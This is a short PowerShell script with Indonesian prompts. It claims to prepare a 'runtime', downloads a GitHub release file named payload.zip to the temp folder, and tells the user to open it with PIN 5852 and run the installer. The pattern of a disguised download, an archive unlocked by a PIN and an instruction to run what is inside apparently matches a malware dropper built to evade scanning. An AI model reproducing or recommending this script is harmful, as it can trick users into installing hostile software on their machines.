$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-n1.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/bessone/peroxy-n1/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
